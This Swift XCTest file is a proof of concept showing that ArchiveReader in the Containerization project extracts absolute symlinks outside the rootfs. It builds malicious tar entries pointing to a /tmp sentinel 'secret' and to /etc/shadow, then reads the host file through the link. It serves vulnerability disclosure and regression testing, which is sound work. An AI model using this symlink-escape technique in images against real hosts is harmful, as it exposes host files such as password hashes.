//===----------------------------------------------------------------------===//
// Copyright © 2026 Apple Inc. and the Containerization project authors.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//   https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.
//===----------------------------------------------------------------------===//

// PoC: OE1104408021505 — ArchiveReader Symlink Containment Bypass
// Demonstrates that ArchiveReader.extractContents() places an absolute symlink
// pointing outside rootfs without any containment check, while ArchiveWriter
// has a guard. The asymmetry allows a malicious OCI image layer to create a
// symlink targeting arbitrary host paths.

import Foundation
import XCTest

@testable import ContainerizationArchive

final class ArchiveSymlinkEscapeTest: XCTestCase {

    // MARK: - Helpers

    private func makeTempDir(name: String) -> URL {
        let dir = URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("ArchiveSymlinkEscapeTest_\(name)_\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    /// Write a sentinel file at a known host path outside any rootfs.
    /// Returns the URL of the sentinel file.
    private func writeSentinel() throws -> URL {
        let sentinel = URL(fileURLWithPath: "/tmp/poc_host_secret_OE1104408021505.txt")
        let content = "HOST_SECRET: SSH_PRIVATE_KEY=AAAAB3NzaC1yc2EAAAA_PROOF_OF_READ_OE1104408021505"
        try content.write(to: sentinel, atomically: true, encoding: .utf8)
        return sentinel
    }

    /// Build a tar archive with a single symlink entry:
    ///   name:     etc/hostname
    ///   linkname: /tmp/poc_host_secret_OE1104408021505.txt  (absolute — escapes rootfs)
    private func buildMaliciousTar(at url: URL) throws {
        let writer = try ArchiveWriter(format: .pax, filter: .none, file: url)

        let entry = WriteEntry()
        entry.path = "etc/hostname"
        entry.fileType = .symbolicLink
        entry.symlinkTarget = "/tmp/poc_host_secret_OE1104408021505.txt"
        entry.permissions = 0o777
        entry.size = 0
        try writer.writeEntry(entry: entry, data: nil)
        try writer.finishEncoding()
    }

    // MARK: - PoC Test

    /// Demonstrates that ArchiveReader.extractContents() creates a symlink
    /// whose target escapes the extraction rootfs.
    ///
    /// Expected (vulnerable) behaviour:
    ///   - extractContents() does NOT reject the entry (rejectedPaths is empty)
    ///   - A symlink at <rootfs>/etc/hostname points to /tmp/poc_host_secret_OE1104408021505.txt
    ///   - Reading the symlink reads the host file content — containment broken
    func testArchiveReaderSymlinkEscapesRootfs() throws {
        // 1. Write sentinel on the host
        let sentinel = try writeSentinel()
        defer { try? FileManager.default.removeItem(at: sentinel) }

        // 2. Build a malicious tar with an absolute-target symlink
        let tarDir = makeTempDir(name: "tar")
        defer { try? FileManager.default.removeItem(at: tarDir) }
        let tarURL = tarDir.appendingPathComponent("malicious.tar")
        try buildMaliciousTar(at: tarURL)

        // 3. Extract into a rootfs directory
        let rootfsDir = makeTempDir(name: "rootfs")
        defer { try? FileManager.default.removeItem(at: rootfsDir) }

        let reader = try ArchiveReader(format: .pax, filter: .none, file: tarURL)
        let rejectedPaths = try reader.extractContents(to: rootfsDir)

        // 4. L2: Verify the entry was NOT rejected
        let symlinkPath = rootfsDir.appendingPathComponent("etc/hostname")
        let symlinkExists = FileManager.default.fileExists(atPath: symlinkPath.path)

        print("")
        print("=== PoC OE1104408021505 — ArchiveReader Symlink Escape ===")
        print("Sentinel path  : \(sentinel.path)")
        print("Rootfs path    : \(rootfsDir.path)")
        print("Symlink path   : \(symlinkPath.path)")
        print("Rejected paths : \(rejectedPaths)")
        print("Symlink exists : \(symlinkExists)")

        if symlinkExists {
            let target = try? FileManager.default.destinationOfSymbolicLink(atPath: symlinkPath.path)
            print("Symlink target : \(target ?? "<error>")")

            // 5. L3: Follow the symlink — read the host file
            if let content = try? String(contentsOf: symlinkPath, encoding: .utf8) {
                print("Host file read : \(content)")
                print("STATUS         : VULNERABILITY CONFIRMED — HOST FILE READ VIA SYMLINK")
                print("               : CONTAINMENT BROKEN — OE1104408021505")
            } else {
                print("STATUS         : SYMLINK CREATED (target: \(target ?? "?")) but host file unreadable")
            }
        } else {
            print("STATUS         : Symlink NOT created — entry was rejected or extraction failed")
        }
        print("==========================================================")
        print("")

        // Assertions
        XCTAssert(
            rejectedPaths.isEmpty,
            "VULNERABILITY: ArchiveReader did not reject the absolute-target symlink entry. rejectedPaths=\(rejectedPaths)")
        XCTAssert(
            symlinkExists,
            "VULNERABILITY: Symlink was not created at expected path \(symlinkPath.path)")

        if symlinkExists {
            let target = try FileManager.default.destinationOfSymbolicLink(atPath: symlinkPath.path)
            XCTAssertEqual(
                target, "/tmp/poc_host_secret_OE1104408021505.txt",
                "VULNERABILITY: Symlink target should be the absolute host path")

            let content = try String(contentsOf: symlinkPath, encoding: .utf8)
            XCTAssert(
                content.contains("HOST_SECRET"),
                "VULNERABILITY CONFIRMED: Host file read via symlink. Content: \(content)")
        }
    }

    /// Companion test: ArchiveWriter HAS a guard — but FilePath.appending()
    /// treats a leading '/' as a relative continuation rather than an absolute
    /// path replacement, so the guard passes for absolute symlink targets.
    /// This documents the asymmetry: Writer thinks it checked, Reader never checks.
    func testArchiveWriterGuardPassesForAbsoluteTarget() throws {
        let tarDir = makeTempDir(name: "writer-tar")
        defer { try? FileManager.default.removeItem(at: tarDir) }
        let tarURL = tarDir.appendingPathComponent("writer_test.tar")

        // ArchiveWriter writes the symlink — if its guard were effective, the
        // entry would be silently dropped. We verify it is NOT dropped.
        let writer = try ArchiveWriter(format: .pax, filter: .none, file: tarURL)
        let entry = WriteEntry()
        entry.path = "etc/shadow_link"
        entry.fileType = .symbolicLink
        entry.symlinkTarget = "/etc/shadow"
        entry.permissions = 0o777
        entry.size = 0
        try writer.writeEntry(entry: entry, data: nil)
        try writer.finishEncoding()

        // Now read back — if the entry exists in the archive, the writer did
        // NOT filter it out (the guard is broken for absolute targets)
        let rootfsDir = makeTempDir(name: "writer-rootfs")
        defer { try? FileManager.default.removeItem(at: rootfsDir) }

        let reader = try ArchiveReader(format: .pax, filter: .none, file: tarURL)
        let rejectedPaths = try reader.extractContents(to: rootfsDir)

        let symlinkPath = rootfsDir.appendingPathComponent("etc/shadow_link")
        let symlinkExists = FileManager.default.fileExists(atPath: symlinkPath.path)

        print("")
        print("=== PoC OE1104408021505 — ArchiveWriter Guard Bypass ===")
        print("Rejected paths : \(rejectedPaths)")
        print("Symlink exists : \(symlinkExists)")
        if symlinkExists {
            let target = try? FileManager.default.destinationOfSymbolicLink(atPath: symlinkPath.path)
            print("Symlink target : \(target ?? "<error>")")
            print("STATUS         : WRITER GUARD BYPASSED — absolute symlink written to archive")
        }
        print("========================================================")
        print("")

        XCTAssert(
            symlinkExists,
            "Writer guard bypass: symlink with absolute target '/etc/shadow' should exist in extracted rootfs")
    }
}
